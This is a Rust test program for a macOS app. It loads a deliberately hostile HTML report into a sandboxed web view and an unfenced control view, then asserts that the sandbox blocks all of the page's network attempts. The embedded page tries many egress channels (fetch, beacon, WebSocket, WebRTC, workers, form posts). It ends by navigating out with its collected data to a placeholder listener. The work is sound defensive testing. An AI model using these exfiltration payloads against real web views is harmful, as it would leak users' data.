//! A hostile report in the Mac's web view: its script runs and nothing it tries reaches this computer's network. The
//! same page in a web view without the fence does, so the tries are real ones.
//!
//! WebKit wants the main thread, which cargo's own runner keeps: this is a program with its own `main`.

#[cfg(target_os = "macos")]
#[path = "../src/report.rs"]
#[allow(unsafe_code)]
mod report;

#[cfg(not(target_os = "macos"))]
fn main() {}

#[cfg(target_os = "macos")]
fn main() {
    mac::run();
}

#[cfg(target_os = "macos")]
mod mac {
    use std::ffi::{CStr, c_void};
    use std::net::{TcpListener, UdpSocket};
    use std::ptr::null_mut;
    use std::sync::{Arc, Mutex};
    use std::time::{Duration, Instant};

    use link::calls::files::{Artifact, Framed, Version};
    use link::wire::Time;
    use rune::raw_window_handle::{HasWindowHandle, RawWindowHandle};
    use rune_objc::runtime::{AnyObject, NSUInteger};
    use rune_objc::{NSString, RcBlock, Retained, autoreleasepool, lookup_class, msg_send};

    /// Each try, then what became of it, again and again as the one who listens may come late.
    const HOSTILE: &str = r#"<!doctype html><body>
<link rel=preconnect href="http://{at}/preconnect"><link rel=stylesheet href="http://{at}/style">
<img src="http://{at}/img"><iframe src="http://{at}/frame"></iframe>
<object data="http://{at}/object"></object><video src="http://{at}/video"></video>
<img id=own src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==">
<form id=f action="http://{at}/form"><input name=a value=b></form>
<script src="http://{at}/script"></script><script>
const did = {};
const attempt = (name, run) => { try { run(); did[name] = "ran"; } catch (e) { did[name] = e.name; } };
const later = (name, run) => { did[name] = "waits"; try { run().then(() => did[name] = "ran", (e) => did[name] = e.name); } catch (e) { did[name] = e.name; } };
later("fetch", () => fetch("http://{at}/fetch", { mode: "no-cors" }));
later("import", () => import("http://{at}/import"));
attempt("beacon", () => navigator.sendBeacon("http://{at}/beacon", "x"));
attempt("xhr", () => { const x = new XMLHttpRequest(); x.open("GET", "http://{at}/xhr"); x.send(); });
attempt("socket", () => new WebSocket("ws://{at}/socket"));
attempt("events", () => new EventSource("http://{at}/events"));
attempt("worker", () => new Worker(URL.createObjectURL(new Blob(["fetch('http://{at}/worker')"]))));
attempt("css", () => { document.body.style.backgroundImage = "url(http://{at}/css)"; });
attempt("font", () => new FontFace("a", "url(http://{at}/font)").load().catch(() => {}));
attempt("rtc", () => {
  const p = new RTCPeerConnection({ iceServers: [{ urls: "stun:{udp}" }] });
  p.createDataChannel("a");
  p.createOffer().then((o) => p.setLocalDescription(o));
});
attempt("window", () => { did.opened = String(open("http://{at}/window")); });
attempt("top", () => { top.location = "http://{at}/top"; });
attempt("form", () => document.getElementById("f").submit());
attempt("store", () => localStorage.setItem("a", "b"));
attempt("parent", () => parent.document.title);
attempt("own", () => { did.image = String(document.getElementById("own").naturalWidth); });
if (location.protocol !== "http:") setInterval(() => {
  did.image = String(document.getElementById("own").naturalWidth);
  parent.postMessage(JSON.stringify(did), "*");
}, 100);
// The last, as it would end the page: it leaves with what it knows.
setTimeout(() => { did.left = "tried"; location = "http://{at}/leave?" + JSON.stringify(did); }, 1500);
</script>"#;

    /// Who came, by what they asked for.
    #[derive(Clone, Default)]
    struct Came(Arc<Mutex<Vec<String>>>);

    impl Came {
        fn all(&self) -> Vec<String> {
            self.0.lock().unwrap().clone()
        }
    }

    fn listen() -> (Came, String, String) {
        let came = Came::default();
        let tcp = TcpListener::bind("127.0.0.1:0").unwrap();
        let udp = UdpSocket::bind("127.0.0.1:0").unwrap();
        let at = (
            tcp.local_addr().unwrap().to_string(),
            udp.local_addr().unwrap().to_string(),
        );
        let (one, two) = (came.clone(), came.clone());
        std::thread::spawn(move || {
            for stream in tcp.incoming().flatten() {
                let one = one.clone();
                std::thread::spawn(move || heard(stream, &one));
            }
        });
        std::thread::spawn(move || {
            while udp.recv_from(&mut [0; 2048]).is_ok() {
                two.0.lock().unwrap().push("rtc".into());
            }
        });
        (came, at.0, at.1)
    }

    fn heard(mut from: std::net::TcpStream, came: &Came) {
        use std::io::{Read, Write};
        let _ = from.set_read_timeout(Some(Duration::from_secs(1)));
        let mut head = [0; 2048];
        let n = from.read(&mut head).unwrap_or(0);
        let head = String::from_utf8_lossy(&head[..n]);
        let path = head
            .split(' ')
            .nth(1)
            .unwrap_or("/connected")
            .trim_start_matches('/');
        came.0
            .lock()
            .unwrap()
            .push(path.split('?').next().unwrap_or_default().into());
        let _ = from.write_all(b"HTTP/1.1 204 No Content\r\nconnection: close\r\n\r\n");
    }

    #[link(name = "CoreFoundation", kind = "framework")]
    unsafe extern "C" {
        static kCFRunLoopDefaultMode: *const c_void;
        fn CFRunLoopRunInMode(mode: *const c_void, seconds: f64, once: u8) -> i32;
    }

    fn turn(seconds: f64) {
        // SAFETY: on the main thread; the mode is the system's.
        autoreleasepool(|| unsafe { CFRunLoopRunInMode(kCFRunLoopDefaultMode, seconds, 0) });
    }

    fn class(name: &CStr) -> &'static rune_objc::runtime::Class {
        lookup_class(name).expect("a class of the system's")
    }

    /// What a script says in the window's own page.
    fn says(view: *mut AnyObject, script: &str) -> Option<String> {
        let (tell, answer) = std::sync::mpsc::channel();
        let then = RcBlock::new(move |got: *mut AnyObject, _error: *mut AnyObject| {
            let got = (!got.is_null()).then(|| {
                // SAFETY: a live object, and `description` a string of its own.
                unsafe {
                    let words: *const std::ffi::c_char = {
                        let words: *mut AnyObject = msg_send![got, description];
                        msg_send![words, UTF8String]
                    };
                    CStr::from_ptr(words).to_string_lossy().into_owned()
                }
            });
            let _ = tell.send(got);
        });
        // SAFETY: a live web view, on the main thread.
        unsafe {
            let (): () = msg_send![
                view,
                evaluateJavaScript: NSString::from_str(script).as_objc_ptr(),
                completionHandler: then.as_raw()
            ];
        }
        let end = Instant::now() + Duration::from_secs(5);
        while Instant::now() < end {
            turn(0.02);
            if let Ok(got) = answer.try_recv() {
                return got;
            }
        }
        None
    }

    pub fn run() {
        // SAFETY: the program's first use of AppKit, on the main thread.
        let _app: *mut AnyObject = unsafe { msg_send![class(c"NSApplication"), sharedApplication] };
        let (free, held) = (listen(), listen());
        let page =
            |to: &(Came, String, String)| HOSTILE.replace("{at}", &to.1).replace("{udp}", &to.2);

        // Without the fence, for what the tries are worth.
        // SAFETY: on the main thread; what `new` gives is owned by the `Retained`.
        let control: Retained<AnyObject> =
            unsafe { Retained::from_retained(msg_send![class(c"WKWebView"), new]) }
                .expect("a web view");
        // SAFETY: a live web view, on the main thread; the strings outlive the call.
        unsafe {
            let _: *mut AnyObject = msg_send![
                control.as_ptr(),
                loadHTMLString: NSString::from_str(&page(&free)).as_objc_ptr(),
                baseURL: null_mut::<AnyObject>()
            ];
        }

        let html = page(&held);
        let of = Arc::new(Artifact {
            name: "tides".into(),
            this: Version {
                version: 1,
                title: "Tides".into(),
                format: "html".into(),
                by: "Lead".into(),
                at: Time(0),
                bytes: html.len() as u64,
            },
            content: html,
            versions: Vec::new(),
        });
        let slot = super::report::view(Framed::new(&of).unwrap()).expect("a web view of its own");
        let RawWindowHandle::AppKit(host) = slot.window_handle().unwrap().as_raw() else {
            panic!("no view of the Mac's");
        };
        // SAFETY: the slot's own live view, which has the web view as its only child.
        let view: *mut AnyObject = unsafe {
            let all: *mut AnyObject =
                msg_send![host.ns_view.as_ptr().cast::<AnyObject>(), subviews];
            assert_eq!(
                {
                    let n: NSUInteger = msg_send![all, count];
                    n
                },
                1
            );
            msg_send![all, firstObject]
        };
        let end = Instant::now() + Duration::from_secs(20);
        let mut last = String::new();
        // It listens until the page says it tried to leave, and a while longer for what is slow.
        let mut stop = None;
        while Instant::now() < stop.unwrap_or(end) {
            let hears = "window.heard || (window.heard = '-', addEventListener('message', e => heard = e.data)), window.heard";
            if let Some(got) = says(view, hears).filter(|g| g.len() > 1) {
                last = got;
            }
            if stop.is_none() && last.contains("\"left\"") {
                stop = Some(Instant::now() + Duration::from_secs(2));
            }
            turn(0.1);
        }
        let mut reached = free.0.all();
        reached.sort();
        reached.dedup();
        println!(
            "without the fence: {reached:?}\nwith it: {last}\nreached: {:?}",
            held.0.all()
        );
        assert!(
            stop.is_some(),
            "the report's script ran to its end, and stayed after it tried to leave"
        );
        for real in ["img", "fetch", "script", "style", "rtc", "leave"] {
            assert!(reached.iter().any(|r| r == real), "{real} is no real try");
        }
        assert!(held.0.all().is_empty());
        assert!(last.contains("\"image\":\"1\""), "its own picture shows");
        let at = says(view, "location.href").unwrap_or_default();
        assert!(at.starts_with("fleetd-report://"), "{at}");
        println!("test a_hostile_report_reaches_nothing ... ok");
    }
}
